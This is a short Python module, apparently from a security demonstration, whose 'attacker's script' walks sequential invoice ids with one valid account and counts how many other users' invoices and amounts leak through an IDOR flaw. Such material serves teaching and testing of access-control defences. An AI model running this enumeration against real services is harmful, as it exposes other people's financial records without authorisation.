"""The attacker's script: walk invoice ids with one valid account and count what leaks.

Author: Animesh Kumar Dubey
"""

from __future__ import annotations

from typing import Callable


def enumerate_ids(get: Callable[[str], tuple[int, dict]], prefix: str, ids: range, my_id: int) -> dict:
    """``get(path) -> (status, body)``; returns how many foreign invoices and cents were exposed."""
    found = foreign = cents = 0
    statuses: dict[int, int] = {}
    for i in ids:
        status, body = get(f"{prefix}/invoices/{i}")
        statuses[status] = statuses.get(status, 0) + 1
        if status == 200:
            found += 1
            if body["owner_id"] != my_id:
                foreign += 1
                cents += body["amount_cents"]
    return {"requests": len(ids), "found": found, "foreign_invoices": foreign, "foreign_cents": cents,
            "statuses": {str(k): v for k, v in sorted(statuses.items())}}
